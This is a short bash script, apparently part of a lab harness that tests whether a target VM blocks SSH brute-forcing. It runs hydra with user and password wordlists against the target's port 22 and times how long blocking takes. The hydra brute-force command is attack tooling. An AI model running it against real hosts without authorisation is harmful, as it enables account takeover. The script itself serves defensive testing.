#!/usr/bin/env bash
set -uo pipefail

source "$(dirname "${BASH_SOURCE[0]}")/common.sh"

TARGET="${1:-${VM1_IP:-}}"
if [[ -z "$TARGET" ]]; then
  echo "Usage: $0 <target-ip>"
  exit 1
fi

require_tool hydra
require_tool bc

echo "Target: $TARGET:22"
port_open "$TARGET" 22 || { echo "SSH port is not reachable before the attack"; exit 1; }

START=$(date +%s.%N)
hydra -L "$ATTACK_DIR/wordlists/users.txt" -P "$ATTACK_DIR/wordlists/passwords.txt" -t 4 -f "ssh://$TARGET" >/tmp/hydra.log 2>&1 &
HYDRA_PID=$!

wait_until_blocked "$TARGET" 22 "$START" 120
RESULT=$?

kill "$HYDRA_PID" >/dev/null 2>&1 || true
exit "$RESULT"
